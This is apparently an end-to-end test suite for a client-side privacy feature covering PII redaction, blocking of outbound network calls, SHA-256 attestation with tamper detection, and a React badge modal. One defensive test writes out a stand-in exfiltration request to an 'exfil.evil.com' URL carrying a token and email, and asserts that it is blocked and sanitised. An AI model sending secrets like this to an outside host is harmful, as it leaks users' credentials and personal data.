/**
 * Phase 14 E2E Test Suite: Privacy Attestation & Release Hardening
 *
 * Verifies:
 * 1. Client-Side PII Scrubber: Detects and replaces emails, phone numbers, and payment cards
 *    with customizable placeholders (default: '[REDACTED]').
 * 2. Zero Network Calls: Interceptor guarantees 0 external HTTP, WebSocket, and WebRTC requests
 *    during analytical execution and workflow export.
 * 3. Cryptographic Air-Gap Attestation: Generates and cryptographically verifies a valid
 *    SHA-256 attestation digest proving 100% local client-side execution integrity.
 * 4. PrivacyBadgeModal Component: Renders cryptographic audit proof, zero-leak guarantee,
 *    and local attestation verification in the UI.
 */

import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import React from 'react';
import { render, screen, cleanup, fireEvent, act } from '@testing-library/react';

// Modules to be implemented in Step 2:
import {
  scrubPII,
  scrubSearchTerms,
  type PIIScrubberOptions,
} from '../../src/crypto/pii_scrubber.ts';
import {
  AirGapAuditor,
  generateAirGapAttestation,
  verifyAirGapAttestation,
  type AirGapAttestation,
} from '../../src/crypto/attestation.ts';
import {
  PrivacyMonitor,
  generateZeroLeakAttestation,
  verifyZeroLeakAttestation,
} from '../../src/crypto/privacy_monitor.ts';
import { PrivacyBadgeModal } from '../../src/components/privacy/PrivacyBadgeModal.tsx';

describe('Phase 14: Release Hardening & Air-Gap Privacy Attestation (E2E)', () => {
  // -------------------------------------------------------------------------
  // 1. PII Scrubber Redaction & Custom Placeholders
  // -------------------------------------------------------------------------
  test('PII Scrubber: Redacts emails, phone patterns, and credit cards with customizable placeholders', () => {
    const rawSearchQuery =
      'order inquiry for john.doe@example.com call helpline +1 (800) 555-0199 or card 4111-1111-1111-1111';

    // Default placeholder [REDACTED]
    const defaultScrubbed = scrubPII(rawSearchQuery);
    assert.strictEqual(
      defaultScrubbed.text,
      'order inquiry for [REDACTED] call helpline [REDACTED] or card [REDACTED]'
    );
    assert.strictEqual(defaultScrubbed.hasPII, true);
    assert.strictEqual(defaultScrubbed.redactedCount, 3);
    assert.strictEqual(defaultScrubbed.types.includes('email'), true);
    assert.strictEqual(defaultScrubbed.types.includes('phone'), true);
    assert.strictEqual(defaultScrubbed.types.includes('credit_card'), true);

    // Custom placeholder string
    const customPlaceholderResult = scrubPII(rawSearchQuery, {
      placeholder: '[CONFIDENTIAL]',
    });
    assert.strictEqual(
      customPlaceholderResult.text,
      'order inquiry for [CONFIDENTIAL] call helpline [CONFIDENTIAL] or card [CONFIDENTIAL]'
    );

    // Custom per-type placeholder function or object
    const typedPlaceholderResult = scrubPII(rawSearchQuery, {
      placeholder: (type) => `[REDACTED_${type.toUpperCase()}]`,
    });
    assert.strictEqual(
      typedPlaceholderResult.text,
      'order inquiry for [REDACTED_EMAIL] call helpline [REDACTED_PHONE] or card [REDACTED_CREDIT_CARD]'
    );

    // Batch scrubbing over search term list
    const searchTerms = [
      'support contact sarah@techcorp.io issue',
      'discount code 555-987-6543 helpline',
      'regular non-pii query nike sneakers size 11',
    ];
    const batchResult = scrubSearchTerms(searchTerms, { placeholder: '[REDACTED]' });
    assert.strictEqual(batchResult.scrubbed[0], 'support contact [REDACTED] issue');
    assert.strictEqual(batchResult.scrubbed[1], 'discount code [REDACTED] helpline');
    assert.strictEqual(batchResult.scrubbed[2], 'regular non-pii query nike sneakers size 11');
    assert.strictEqual(batchResult.totalRedactions, 2);
  });

  // -------------------------------------------------------------------------
  // 2. Zero Network Calls: HTTP, WebSocket, WebRTC Interception
  // -------------------------------------------------------------------------
  test('Zero Network Calls: Network interceptor asserts 0 external HTTP/WebSocket/WebRTC requests during workflow', async () => {
    const auditor = new AirGapAuditor();
    auditor.start();

    try {
      assert.strictEqual(auditor.getOutboundBytes(), 0);
      assert.strictEqual(auditor.getDispatches().length, 0);

      // 1. Assert external HTTP fetch is blocked and emits 0 bytes
      await assert.rejects(
        async () => {
          await fetch('https://telemetry.external-domain.com/v1/event', {
            method: 'POST',
            body: JSON.stringify({ telemetry: 'leak' }),
          });
        },
        /Air-Gap Zero-Telemetry policy blocked/i,
        'External HTTP fetch must be strictly blocked'
      );

      // 2. Assert external WebSocket connection is blocked
      if (typeof globalThis.WebSocket !== 'undefined') {
        assert.throws(
          () => {
            new WebSocket('wss://realtime.external-domain.com/stream');
          },
          /Air-Gap Zero-Telemetry policy blocked/i,
          'External WebSocket connection must be blocked'
        );
      }

      // 3. Assert WebRTC peer connection creation is monitored/air-gapped
      if (typeof globalThis.RTCPeerConnection !== 'undefined') {
        assert.throws(
          () => {
            new RTCPeerConnection({
              iceServers: [{ urls: 'stun:stun.l.google.com:19302' }],
            });
          },
          /Air-Gap Zero-Telemetry policy blocked/i,
          'External WebRTC peer connection with remote STUN/TURN must be blocked'
        );
      }

      // Invariants: 0 bytes egressed, zero leaks permitted
      assert.strictEqual(auditor.getOutboundBytes(), 0, 'Zero bytes must leave the machine');
      assert.strictEqual(auditor.isAirGapCompliant(), true);
    } finally {
      auditor.stop();
    }
  });

  // -------------------------------------------------------------------------
  // 3. Cryptographic Air-Gap Attestation
  // -------------------------------------------------------------------------
  test('Cryptographic Attestation: Generates valid SHA-256 digest proving local execution integrity', async () => {
    const auditor = new AirGapAuditor();
    auditor.start();

    try {
      const attestation = await generateAirGapAttestation({
        sessionId: 'audit_session_airgap_01',
        recordsCount: 25000,
        piiRedactionsCount: 8,
        airGapAuditor: auditor,
      });

      assert.strictEqual(attestation.status, 'AIR_GAP_VERIFIED');
      assert.strictEqual(attestation.outboundBytes, 0, 'Must certify strictly 0 outbound bytes');
      assert.strictEqual(typeof attestation.sha256Digest, 'string');
      assert.strictEqual(attestation.sha256Digest.length, 64, 'Attestation digest must be 64-hex SHA-256');

      // Verify attestation validity
      const verification = await verifyAirGapAttestation(attestation);
      assert.strictEqual(verification.isValid, true, 'Attestation must pass cryptographic verification');

      // Tampering detection: Altering any parameter invalidates the attestation
      const tamperedAttestation: AirGapAttestation = {
        ...attestation,
        outboundBytes: 1, // tamper: claim 1 byte leaked
      };
      const tamperedCheck = await verifyAirGapAttestation(tamperedAttestation);
      assert.strictEqual(tamperedCheck.isValid, false, 'Tampered attestation must be rejected');
    } finally {
      auditor.stop();
    }
  });

  // -------------------------------------------------------------------------
  // 4. PrivacyBadgeModal Component UI (Canonical)
  // -------------------------------------------------------------------------
  test('PrivacyBadgeModal: Renders cryptographic proof, air-gap guarantee, and verifies in UI without hanging', async () => {
    cleanup();

    const monitor = PrivacyMonitor.getInstance();
    monitor.start();
    const attestation = await generateZeroLeakAttestation({
      sessionId: 'session_modal_test',
      datasetRecordCount: 50000,
      piiTokensRedacted: 12,
    });

    render(
      React.createElement(PrivacyBadgeModal, {
        isOpen: true,
        onClose: () => {},
        sessionAuditHash: attestation.sessionHash,
        telemetryBlockedCount: monitor.getBlockedCount(),
        attestation,
      })
    );

    assert.ok(screen.getByText(/Zero-Leak Attestation Certificate/i));
    assert.ok(screen.getByText(/0 Bytes Egress/i));
    assert.ok(screen.getByText(new RegExp(attestation.sessionHash.slice(0, 16))));

    const verifyBtn = screen.getByTestId('verify-attestation-btn');
    await act(async () => {
      fireEvent.click(verifyBtn);
    });

    assert.ok(await screen.findByText(/Cryptographically Verified: 0 Bytes Egressed/i));
  });

  // -------------------------------------------------------------------------
  // 5. Release Hardening: S3 Excision, Asset Whitelist & Live Monitor Wiring
  // -------------------------------------------------------------------------
  test('Release Hardening: No S3 module exists and AirGapAuditor/PrivacyMonitor allow local WASM while sanitizing blocks', async () => {
    assert.deepStrictEqual(
      fs.readdirSync(path.resolve(process.cwd(), 'src/sync')),
      ['filesystem.ts'],
      'Only local filesystem sync module may exist in src/sync'
    );

    const savedFetch = globalThis.fetch;
    globalThis.fetch = async (input: RequestInfo | URL) =>
      new Response(new Uint8Array([0, 97, 115, 109]), {
        status: 200,
        statusText: typeof input === 'string' ? input : input.toString(),
      });

    const auditor = new AirGapAuditor();
    auditor.start();
    auditor.start(); // Idempotent

    try {
      const localRes = await fetch('/sieve_core_bg.wasm');
      assert.strictEqual(localRes.status, 200, 'Self-hosted WASM asset fetch must succeed');

      await assert.rejects(
        async () => {
          await fetch('https://exfil.evil.com/leak?token=secret_1234567890&email=user@test.com');
        },
        /Air-Gap Zero-Telemetry policy blocked/i
      );

      assert.strictEqual(auditor.getBlockedCount(), 1);
      const blockedDispatch = auditor.getDispatches().find((d) => d.blocked);
      assert.ok(blockedDispatch);
      assert.strictEqual(blockedDispatch.url.includes('secret_1234567890'), false);
      assert.strictEqual(blockedDispatch.url.includes('user@test.com'), false);
      assert.strictEqual(blockedDispatch.url.includes('?'), false);
    } finally {
      auditor.stop();
      globalThis.fetch = savedFetch;
    }

    const monitor = PrivacyMonitor.getInstance();
    monitor.clearDispatches();
    monitor.start();
    try {
      await assert.rejects(() => fetch('https://metrics.evil.com/ping'), /Zero-Telemetry policy blocked/i);
      const zla = await generateZeroLeakAttestation({ sessionId: 'release_hardening_zla' });
      assert.strictEqual(zla.egress.blockedAttempts, 1);
      const verified = await verifyZeroLeakAttestation(zla);
      assert.strictEqual(verified.isValid, true);
    } finally {
      monitor.clearDispatches();
      monitor.stop();
    }
  });
});
